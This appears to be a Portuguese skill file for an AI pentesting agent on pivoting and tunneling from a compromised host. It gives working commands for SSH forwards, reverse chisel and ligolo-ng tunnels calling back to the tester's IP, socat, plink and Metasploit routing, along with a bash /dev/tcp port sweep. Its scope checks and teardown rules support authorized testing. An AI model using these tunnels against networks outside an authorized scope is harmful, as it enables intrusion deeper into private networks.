---
name: pivoting-tunneling
description: >
  Alcance serviço ou rede interna em escopo a partir de host já comprometido com SSH,
  SOCKS, chisel, ligolo ou proxychains. Use para porta em loopback, sub-rede interna ou
  falta de rota; registre e reverta túneis.
---

# Pivoting & Tunneling Skill

Guia de metodologia para transformar **um** host comprometido em ponto de entrada para redes e
serviços que antes eram inalcançáveis. O foothold raramente é o alvo final: ele costuma ter uma
segunda interface, enxergar uma sub-rede que você não roteia, ou rodar serviços amarrados a
`127.0.0.1` que não aparecem no scan externo. Pivotar é usar esse host como ponte.

A regra central: **antes de concluir que "não há rota", prove que enumerou a superfície interna do
pivot** (interfaces, rotas, vizinhos ARP, portas em loopback) e que montou pelo menos um túnel para
testá-la. "Não alcanço a próxima máquina" quase sempre significa "ainda não montei o túnel".

Antes de abrir túnel ou rota, confirme que a rede de destino está no escopo.
Registre portas, processos, rotas e interfaces criadas para encerrá-las ao fim
da prova; use o contrato em `docs/engagement-contract.md`.

---

## Quando usar e quando não usar

**Use** quando já há um host comprometido e o obstáculo é alcance: serviço amarrado a `127.0.0.1` no
pivot, sub-rede interna que o atacante não roteia, ou falta de rota até um alvo em escopo.

**Não use:**

| Situação | Vai para |
|---|---|
| Avaliar impacto, credenciais ou movimento lateral no host já acessado | `post-exploitation` |
| Ainda não há acesso a nenhum host | A skill do vetor (`web-exploitation`, `payload-delivery`) ou `engagement-recon` |
| Falta privilégio no pivot (root/SYSTEM) e não rota | `privesc-linux` ou `privesc-windows` |
| Não se sabe se há rede interna nem o que tentar a seguir | `progression` |
| O serviço já está alcançável e a pergunta é como atacá-lo | A skill do serviço (`web-exploitation`, `active-directory`, ...) |

---

## Entrada exigida

| Entrada | Se faltar |
|---|---|
| Acesso confirmado ao pivot (shell, SSH ou sessão) e o registro de como foi obtido | Pare: volte à skill que abre o acesso |
| Rede ou serviço de destino dentro dos ativos em escopo de `docs/engagement-contract.md` | Pare: não abra túnel nem rota para destino fora do escopo ou não confirmado; pergunte |
| Permissão para subir binário e abrir porta ou processo no pivot (modificações) | Use só o que é nativo e já autorizado (ex.: `ssh -L`) ou pergunte |
| Caminho de volta ao seu host, se o túnel for reverso (IP e porta alcançáveis pelo pivot) | Use forward direto, ou escolha outra técnica na seção 4 |
| Lugar para registrar o que será criado (portas, processos, rotas, interfaces, binários) | Abra o registro antes do primeiro túnel |

---

## 1. Conceitos mínimos

- **Port forward local (`-L`).** Abre uma porta na **sua** máquina (ou no pivot) que encaminha para
  um `host:porta` alcançável pelo pivot. Use quando quer bater num **serviço específico** interno a
  partir do seu Kali, como se fosse local.
- **Port forward remoto/reverso (`-R`).** Abre uma porta no **lado remoto** que encaminha de volta
  para um destino alcançável pelo seu lado. É o modo preferido quando o pivot **não aceita conexões
  de entrada** (firewall/NAT) mas consegue sair para você — ele inicia a conexão, você recebe.
- **Port forward dinâmico / SOCKS (`-D`).** Em vez de uma porta fixa para um destino fixo, abre um
  **SOCKS proxy**: um só túnel que alcança **qualquer** `host:porta` que o pivot enxergue. É o
  canivete do pivoting — uma porta SOCKS + `proxychains` manda qualquer ferramenta por ela.
- **SOCKS proxy.** Protocolo (SOCKS4/5) em que um cliente pede ao proxy "conecte em X:Y por mim". O
  proxy faz a conexão TCP e repassa os bytes. É TCP (e, no SOCKS5, DNS); **não** carrega pacotes
  brutos (SYN/ICMP) nem, de modo geral, UDP.
- **Tunelamento.** Encapsular um tráfego dentro de outro canal (SSH, HTTPS, TLS) para atravessar o
  pivot. Um túnel pode expor uma porta, um SOCKS, ou uma **interface de rede inteira** (modo VPN-like,
  como ligolo-ng e sshuttle).
- **Double pivot (pivot encadeado).** A rede B só é vista pelo host 1; a rede C só é vista pelo host 2,
  que está na rede B. Você pivota do host 1 para chegar no host 2 e, de lá, abre **outro** túnel para
  a rede C. Túneis empilhados — e a latência/fragilidade somam.
- **Por que pivotar.** Segmentação de rede: o alvo real (DC, banco, serviço de gestão) fica numa VLAN
  que seu Kali não roteia. O host comprometido é a única máquina que fala com os dois lados. Sem
  pivot, a enumeração para na borda.

---

## 2. Ferramentas essenciais

| Ferramenta | Papel no pivoting | Quando preferir |
|---|---|---|
| `ssh` (`-L` / `-R` / `-D`) | Forward local, reverso e SOCKS dinâmico | Há credencial/chave SSH no pivot; nativo, confiável |
| `chisel` | Túnel sobre HTTP/WS; SOCKS reverso e port forward | Sem SSH; pivot só fala HTTP de saída; binário único Go |
| `ligolo-ng` | Interface `tun` tipo-VPN; roteia **sub-redes inteiras** | Quer a rede toda, scan nativo (`-sS`), sem proxychains |
| `proxychains` / `proxychains-ng` (`proxychains4`) | Força qualquer ferramenta por um SOCKS | Sempre que tiver um SOCKS e a ferramenta não suportar proxy |
| `sshuttle` | "VPN pobre" sobre SSH; roteia sub-redes | Acesso SSH + Python no pivot; quer transparência sem proxychains |
| `socat` | Relay TCP/UDP simples ponto-a-ponto | Redirecionar uma porta sem SSH; encadear saltos |
| `plink.exe` (PuTTY) | SSH forwarding a partir de um pivot **Windows** | Pivot Windows sem OpenSSH; `-L`/`-R`/`-D` como no ssh |
| Metasploit `autoroute` + `socks_proxy` + `portfwd` | Rota e SOCKS dentro de uma sessão meterpreter | Já tem meterpreter; integra com os módulos do framework |

Observações:
- `chisel` e `ligolo-ng` são binários estáticos em Go: compile uma vez e rode no pivot (Linux ou
  Windows) sem dependências. Prefira a **mesma versão** nos dois lados (server/proxy e client/agent).
- `proxychains-ng` é o fork mantido; o binário costuma se chamar `proxychains4`. Config em
  `/etc/proxychains4.conf` (ou `~/.proxychains/proxychains.conf`).
- **Estado de verificação (2026-11-26).** `conferido` (opções batem com `--help`/`man`, sem execução
  contra alvo) em Kali Rolling: `ssh` (OpenSSH 10.6p1), `proxychains4` 4.17, `socat` 1.8.1.3, `nmap`
  7.991, `ip`/`ss` (iproute2 7.3.0), `nc` tradicional 1.10, Metasploit 6.5.7 (`post/multi/manage/autoroute`,
  `auxiliary/server/socks_proxy`, `portfwd`; o script `run autoroute` ainda existe e avisa que foi
  substituído pelo post-module). `não instalado` no sistema de conferência: `chisel`, `ligolo-ng`,
  `sshuttle`. `não verificado`: `plink.exe` e os comandos Windows, e o funcionamento de qualquer túnel.
  Em outro sistema ou versão, confira `--help` antes de usar (chisel e ligolo-ng mudam flags entre releases).

---

## 3. Descoberta da superfície interna

Antes de montar qualquer túnel, enumere **o que o pivot enxerga**. Rode isto no host comprometido:

```bash
# Portas em escuta — inclui as amarradas a 127.0.0.1 que o scan externo não vê
ss -tlnp            # TCP listening, numérico, com processo (preferir a netstat)
ss -tlpn ; ss -ulpn # TCP e UDP
netstat -antp       # fallback onde ss não existe

# Interfaces e endereços — a 2ª interface revela a 2ª rede
ip -br addr         # resumo; procure uma interface numa sub-rede diferente da sua
ifconfig -a         # fallback

# Rotas — para onde o pivot sabe ir
ip route            # sub-redes roteadas = alvos de pivot
route -n            # fallback

# Vizinhos já conhecidos (hosts vivos na rede interna, de graça)
ip neigh            # tabela ARP/ND
arp -a              # fallback

# Resolução de nomes interna (hostnames de alvos internos)
cat /etc/hosts /etc/resolv.conf
```

No Windows, o equivalente:
```cmd
netstat -ano                 :: portas em escuta + PID
ipconfig /all                :: interfaces, sub-redes, DNS
route print                  :: tabela de rotas
arp -a                       :: vizinhos conhecidos
```

**Leitura dos resultados:**
- Uma interface numa sub-rede diferente da sua, ou uma rota para uma sub-rede que você não alcança,
  é o gatilho de pivot — há rede do outro lado.
- Serviço escutando só em `127.0.0.1` (ex.: MySQL `3306`, Redis `6379`, um painel admin em `8080`)
  é superfície nova: invisível de fora, acessível via port forward local ou SOCKS.
- A tabela ARP/ND já entrega IPs de hosts vivos na rede interna — ponto de partida do scan.

**Varredura inicial através do pivot (barata):** antes de um scan completo, confirme alcance de
hosts/portas. Com um SOCKS montado (seção 4), um `proxychains nmap -sT -Pn` enxuto (seção 5); ou,
sem túnel ainda, um one-liner de varredura de porta em bash direto do pivot:
```bash
# No pivot: sweep rápido de uma porta numa sub-rede (TCP connect via /dev/tcp do bash)
for i in $(seq 1 254); do (echo >/dev/tcp/10.10.20.$i/445) >/dev/null 2>&1 && echo "10.10.20.$i:445 aberto"; done
```

---

## 4. Técnicas

Cada técnica traz o comando real e o critério de escolha. Escolha pela restrição do ambiente (há SSH?
o pivot aceita entrada? quer uma porta ou a rede toda?), não por preferência.

### 4.1 SSH forwarding (local / remote / dynamic)

Nativo e confiável quando você tem credencial ou chave SSH válida no pivot. Flags úteis: `-N` (não
executa comando remoto), `-f` (vai para background), `-g` (permite que outros hosts usem a porta
encaminhada).

**Local (`-L`) — alcançar um serviço interno específico:**
```bash
# Expõe no SEU Kali a porta 127.0.0.1:13306 -> (pelo pivot) 10.10.20.5:3306
ssh -N -L 13306:10.10.20.5:3306 user@PIVOT
# Agora: mysql -h 127.0.0.1 -P 13306 -u root -p
```

**Remote/reverso (`-R`) — quando o pivot não aceita conexões de entrada:**
```bash
# Rodado NO pivot (que consegue sair para você). Abre no SEU Kali a porta 2222
# que encaminha para o 10.10.20.5:22 interno.
ssh -N -R 2222:10.10.20.5:22 kali@SEU_IP
# No seu Kali: ssh user@127.0.0.1 -p 2222
```

**Dynamic (`-D`) — SOCKS proxy, o modo mais versátil:**
```bash
# Abre um SOCKS5 em 127.0.0.1:1080 no seu Kali; alcança QUALQUER host:porta que o pivot veja
ssh -N -D 1080 user@PIVOT
```
Configure o `proxychains4.conf` e mande qualquer ferramenta pelo SOCKS:
```
# /etc/proxychains4.conf (final do arquivo)
[ProxyList]
socks5 127.0.0.1 1080
```
```bash
proxychains4 curl http://10.10.20.5/
proxychains4 nmap -sT -Pn -n -p 22,80,445 10.10.20.5     # ver seção 5
```

**Salto direto sem foothold interativo (`-J` / ProxyJump):** se só quer chegar num host interno via
pivot sem abrir shell no pivot:
```bash
ssh -J user@PIVOT alvouser@10.10.20.5
```

### 4.2 chisel — SOCKS reverso e port forward sobre HTTP/WS

Use quando **não** há SSH e o pivot só consegue falar HTTP de saída. `chisel` tuneliza sobre
WebSocket/HTTP; um binário Go estático nos dois lados.

**SOCKS reverso (o caso mais comum):**
```bash
# 1) No seu Kali (server), modo reverso:
chisel server -p 8000 --reverse
# 2) No pivot (client) — abre no server um SOCKS que sai pela rede do pivot:
./chisel client SEU_IP:8000 R:socks
# -> SOCKS5 fica em 127.0.0.1:1080 no seu Kali. Use com proxychains (seção 4.1).
```
Especificar porta do SOCKS: `R:1080:socks`.

**Port forward reverso de um serviço específico:**
```bash
# No pivot: expõe no seu Kali a porta 3306 apontando para o MySQL interno
./chisel client SEU_IP:8000 R:3306:10.10.20.5:3306
```

**Forward direto (não reverso) — quando VOCÊ alcança o chisel server no pivot:**
```bash
# No pivot: chisel server -p 8000
# No seu Kali: abre local:1234 -> (pelo pivot) 10.10.20.5:80
chisel client PIVOT:8000 1234:10.10.20.5:80
```

### 4.3 ligolo-ng — interface tun (VPN-like), preferido para redes inteiras

Quando quer **a sub-rede toda** e não só uma porta, ligolo-ng é a melhor opção: cria uma interface
`tun` no seu Kali e roteia a sub-rede por ela. Com isso, `nmap -sS`, ICMP e outras ferramentas
funcionam **nativamente**, sem `proxychains`. Componentes: `proxy` (no seu Kali) e `agent` (no pivot).

```bash
# 1) No seu Kali: criar a interface tun uma única vez
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up

# 2) No seu Kali: subir o proxy (self-signed cert). Escuta em :11601 por padrão.
./proxy -selfcert

# 3) No pivot (Linux ou Windows): conectar o agent de volta ao proxy
./agent -connect SEU_IP:11601 -ignore-cert

# 4) No console do ligolo-ng (proxy): selecionar a sessão e iniciar o túnel
#    session        -> escolher a sessão do agent conectado
#    start          -> inicia o roteamento pela interface tun (builds antigos: 'tun')
#    ifconfig       -> mostra as redes que o agent enxerga

# 5) De volta no shell do Kali: rotear a sub-rede interna pela interface ligolo
sudo ip route add 10.10.20.0/24 dev ligolo
```
Depois disso, qualquer ferramenta no Kali fala direto com `10.10.20.0/24`:
```bash
nmap -sS -p- 10.10.20.5          # SYN scan nativo pela tun, sem proxychains
```
Para alcançar **um serviço do próprio agent** (ou receber conexões de volta, p.ex. um reverse shell
da rede interna), use `listener_add` no console do ligolo-ng para redirecionar uma porta do agent
para o seu Kali. Builds recentes também gerenciam a `tun` pelo console (`interface_create`,
`interface_add_route`) — o método de `ip route` acima funciona em qualquer versão.

### 4.4 sshuttle — "VPN pobre" sobre SSH

Roteia uma sub-rede inteira por SSH de forma transparente (sem proxychains), desde que o pivot tenha
**SSH + Python**. Bom para trabalhar com ferramentas que não respeitam SOCKS.
```bash
# Roteia 10.10.20.0/24 pelo pivot; --dns tuneliza também a resolução de nomes
sshuttle -r user@PIVOT 10.10.20.0/24 --dns
# Vários segmentos:
sshuttle -r user@PIVOT 10.10.20.0/24 10.10.30.0/24
```
Limitação: transporta TCP (e DNS com `--dns`); não carrega ICMP, então `ping`/`-sn` por ICMP não
passam — use scan TCP.

### 4.5 socat relay e plink (Windows)

**socat — relay TCP simples**, útil para redirecionar uma porta ou encadear saltos sem SSH:
```bash
# No pivot: tudo que chegar em :8080 é repassado para o 10.10.20.5:80 interno
socat TCP-LISTEN:8080,fork,reuseaddr TCP:10.10.20.5:80
# No seu Kali: curl http://PIVOT:8080/  -> atinge o serviço interno
```

**plink.exe (PuTTY) — SSH forwarding a partir de um pivot Windows** sem OpenSSH. Mesma lógica de
`-L`/`-R`/`-D` do ssh:
```cmd
:: Reverso: expõe o RDP interno no seu Kali (porta 3389) a partir do Windows
plink.exe -ssh -R 3389:127.0.0.1:3389 kali@SEU_IP -pw SENHA
:: SOCKS dinâmico a partir do Windows
plink.exe -ssh -D 1080 kali@SEU_IP -pw SENHA
:: Aceitar a host key de forma não-interativa:
cmd.exe /c echo y | plink.exe -ssh -R 3389:127.0.0.1:3389 kali@SEU_IP -pw SENHA
```

### 4.6 Metasploit — autoroute + socks_proxy + portfwd

Quando já tem uma sessão **meterpreter**, o framework roteia por ela sem binário extra.
```bash
# Dentro da sessão meterpreter: adiciona rota para a sub-rede interna
meterpreter > run autoroute -s 10.10.20.0 -n 255.255.255.0
meterpreter > run autoroute -p                 # lista as rotas ativas
# (alternativa como post-module, a partir do console msf, com a sessão em SESSION)
# use post/multi/manage/autoroute; set SUBNET 10.10.20.0; set SESSION 1; run
```
Agora os módulos do msf já alcançam a sub-rede. Para ferramentas **externas** (nmap, curl), exponha
um SOCKS que usa essas rotas:
```bash
msf6 > use auxiliary/server/socks_proxy
msf6 > set VERSION 5
msf6 > set SRVPORT 1080
msf6 > run -j
# proxychains4 (socks5 127.0.0.1 1080) -> qualquer ferramenta pela rota do meterpreter
```
Para expor **uma porta** interna localmente, sem SOCKS:
```bash
# Abre no seu Kali a porta local 3389 -> 10.10.20.5:3389 pela sessão
meterpreter > portfwd add -l 3389 -p 3389 -r 10.10.20.5
meterpreter > portfwd list
```

### 4.7 Double pivot (encadear túneis)

A rede C só é vista pelo host 2, que está na rede B (vista só pelo host 1). Encadeie:

- **ligolo-ng (mais limpo):** conecte um **segundo agent** (no host 2) ao mesmo proxy; cada sessão é
  roteada pela sua própria interface `tun`/rota. Adicione `ip route add <rede_C> dev <tun2>` apontando
  para a sessão do host 2. Sem empilhar proxychains.
- **chisel encadeado:** no host 1, suba um `chisel server`; o host 2 roda um `chisel client` apontando
  para o host 1, que por sua vez reencaminha para o seu Kali. Cada salto é um SOCKS/forward.
- **proxychains empilhado (SSH):** abra um `-D` do Kali ao host 1; de dentro, outro `-D` do host 1 ao
  host 2. No `proxychains4.conf`, liste os dois SOCKS em cadeia:
  ```
  [ProxyList]
  socks5 127.0.0.1 1080   # SOCKS do salto 1
  socks5 127.0.0.1 1081   # SOCKS do salto 2 (encaminhado para o Kali)
  ```
  Com `dynamic_chain` ativo no topo do config, o tráfego atravessa os dois em ordem.

Cada salto soma latência e um ponto de falha. Prefira ligolo-ng quando o double pivot for necessário.

---

## 5. Escanear e atacar através do túnel

A forma de escanear depende do **tipo** de túnel:

**Através de um SOCKS (proxychains):** só passa **TCP full-connect**. Portanto:
```bash
proxychains4 nmap -sT -Pn -n -p 22,80,139,445,3389 10.10.20.5
```
- `-sT` (TCP connect): obrigatório. `-sS` (SYN) usa raw sockets e **não** passa por SOCKS.
- `-Pn`: pule host discovery — ping ICMP/ARP não atravessa o proxy; sem isso o nmap "descarta" o host.
- `-n`: não resolva DNS (evita vazamento e lentidão); resolva nomes à parte se precisar.
- Sem `-sU` (UDP): SOCKS é TCP. Sem scripts que dependam de ICMP/raw.
- Prefira listas curtas de portas; cada porta é uma conexão TCP via proxy, então é **lento**.

**Através de uma interface tun (ligolo-ng / sshuttle):** é roteamento real, então o scan é nativo:
```bash
nmap -sS -p- --min-rate 1000 10.10.20.5     # SYN, ICMP, UDP funcionam (ligolo)
```
Essa é a grande vantagem do modo VPN-like: todas as ferramentas funcionam sem adaptação.

**Alternativa — scan a partir do próprio pivot:** suba um binário estático de scan no pivot
(nmap estático, ou um sweep em bash via `/dev/tcp` como na seção 3) e escaneie de dentro, trazendo só
o resultado. Evita a lentidão do proxychains para varreduras largas.

Para **atacar** depois de mapear: ferramentas que aceitam proxy nativo (ex.: muitas suportam variável
de ambiente ou flag de SOCKS) podem ir direto; as que não aceitam vão por `proxychains4`. Pela `tun`
do ligolo-ng, nada disso é necessário — aponte a ferramenta para o IP interno.

---

## 6. Critério de saída

Saia quando houver um veredito (um dos três abaixo) e:

- o registro lista cada túnel: método, comando, portas, processos (PID), rotas e interfaces criadas
  no pivot e no seu host, e binários enviados ao pivot (caminho e hash);
- ao fim da prova, cada item foi revertido e conferido (processo encerrado, porta fechada, `ip route
  del`, interface removida, binário apagado), ou o túnel foi entregue aberto à skill seguinte com
  essa pendência anotada.

**Vereditos:**

- **Rota estabelecida:** você consegue, do seu Kali, abrir uma conexão TCP a um `host:porta` interno
  que antes não respondia — comprovado por um `proxychains4 nc -zv <ip> <porta>` que conecta, um
  `curl` que retorna, ou um `nmap -sT -Pn` que marca a porta como `open`. Documente o IP, a porta e o
  método de túnel.
- **Rota parcial:** o túnel subiu mas só parte da sub-rede responde (firewall interno, segmentação
  mais fina). Registre o que responde e o que não — pode exigir um segundo pivot (seção 4.7).
- **Sem rota (ainda):** o túnel caiu, o SOCKS não aceita conexão, ou todo host interno aparece
  filtrado. Antes de declarar "não há rota", confirme: o túnel está vivo? usou `-sT -Pn` (e não
  `-sS`)? a sub-rede do `ip route`/`arp` do pivot bate com a que você está mirando? o firewall do
  pivot não está bloqueando a porta do túnel?

---

## 7. Fluxo resumido

1. **Enumerar a superfície interna** do pivot (seção 3): `ss -tlnp`, `ip addr`, `ip route`,
   `ip neigh`. Há 2ª rede, rota desconhecida ou serviço em loopback? Então há o que pivotar.
2. **Escolher a técnica** pela restrição: SSH disponível → `-L`/`-R`/`-D`; sem SSH, só HTTP de saída →
   `chisel`; quer a rede inteira / scan nativo → `ligolo-ng` (ou `sshuttle`); já tem meterpreter →
   `autoroute` + `socks_proxy`.
3. **Montar o túnel**; se o pivot não aceita entrada, usar o modo **reverso** (`-R`, `R:socks`,
   agent→proxy).
4. **Confirmar a rota** com um teste barato (`nc -zv` / `curl` via proxychains, ou ping pela tun).
5. **Escanear através do túnel** respeitando o tipo (SOCKS → `-sT -Pn -n`; tun → scan nativo).
6. **Atacar** os alvos internos mapeados (com a skill do serviço, seção 9); se houver mais uma camada de rede, **encadear** (double
   pivot, seção 4.7).
7. Registre a rota no inventário (IP/porta/método) — ver `progression`.
8. Ao fim da prova, **reverta** túneis, rotas, interfaces e binários (seção 6).

---

## 8. Armadilhas e erros comuns

- **`nmap -sS` por SOCKS não funciona.** SYN scan usa raw sockets; proxychains intercepta apenas
  `connect()` da libc. Por SOCKS use sempre `-sT`. SYN só pela `tun` do ligolo-ng/sshuttle.
- **Esquecer o `-Pn`.** Por um proxy, o host discovery (ping ICMP/ARP) não passa e o nmap trata o
  host como "down", pulando o scan inteiro. Sempre `-Pn` através de SOCKS.
- **Vazamento / falha de DNS pelo proxychains.** Por padrão a resolução pode vazar pela sua máquina
  ou falhar. Use `-n` no nmap e, no `proxychains4.conf`, controle `proxy_dns` conscientemente; resolva
  nomes internos à parte (ex.: via o DNS interno descoberto em `/etc/resolv.conf`).
- **UDP não passa por SOCKS.** SOCKS (na prática) é TCP. Serviços UDP (SNMP, DNS, alguns RPC) exigem a
  `tun` do ligolo-ng ou scan a partir do próprio pivot.
- **MTU / interface tun.** Pela `tun`, pacotes grandes podem fragmentar ou sumir; se conexões
  "travam" após o handshake, suspeite de MTU e ajuste (`ip link set <tun> mtu <menor>`).
- **Perder o túnel.** SSH sem `-N`/keepalive cai; chisel/ligolo sem reconexão morrem junto com a
  sessão. Rode em `tmux`/background, use keepalive (`ServerAliveInterval` no SSH) e tenha o comando de
  resubida à mão — perder o túnel no meio do ataque custa tempo e pode derrubar shells internos.
- **Versões incompatíveis** entre os dois lados do chisel/ligolo-ng causam falha silenciosa de
  conexão. Garanta o mesmo release.
- **Confundir sub-rede do pivot com a sua.** Rotear `10.10.20.0/24` pela `tun` quando o alvo está em
  `10.10.30.0/24` dá "sem rota". Confira sempre a sub-rede real em `ip route`/`ip addr` do pivot.
- **Abrir SOCKS em `0.0.0.0`.** Um SOCKS exposto na interface externa vira porta de entrada para
  terceiros. Amarre a `127.0.0.1` (padrão do `-D`); exponha para outros hosts só com `-g` e consciência.
- **Scan largo por proxychains é lento demais.** Varrer `-p-` numa sub-rede via SOCKS leva um tempo
  enorme; escaneie portas-alvo curtas, ou use a `tun`, ou escaneie de dentro do pivot.

---

## 9. Próxima skill

- Rota estabelecida até um serviço: a skill do serviço alcançado (`web-exploitation`,
  `web-api-authorization`, `jwt-pentest`, `active-directory`), com o túnel anotado como dependência.
- Novo host acessado através do túnel: `post-exploitation`; para elevar nele, `privesc-linux` ou
  `privesc-windows`.
- Rota parcial, sem rota, ou rede nova sem próximo passo claro: `progression`.
- Prova concluída e túneis revertidos: `report-retest`.

---

## Referências

- [HackTricks — Tunneling and Port Forwarding](https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding)
- [ligolo-ng — repositório e README (nicocha30)](https://github.com/nicocha30/ligolo-ng)
- [chisel — repositório e README (jpillora)](https://github.com/jpillora/chisel)
- [proxychains-ng (rofl0r)](https://github.com/rofl0r/proxychains-ng)
- [sshuttle — documentação](https://sshuttle.readthedocs.io/)
- [OpenSSH — manual do `ssh` (`-L`/`-R`/`-D`/`-J`)](https://man.openbsd.org/ssh)
- [Metasploit — Pivoting (autoroute, socks_proxy, portfwd)](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [0xdf — pivoting / tunneling nos writeups do HTB](https://0xdf.gitlab.io/)
- [IppSec — vídeos de máquinas HTB (pivoting na prática)](https://www.youtube.com/c/ippsec)
- Skills correlatas: `progression`, `post-exploitation`,
  `privesc-linux`, `privesc-windows`.
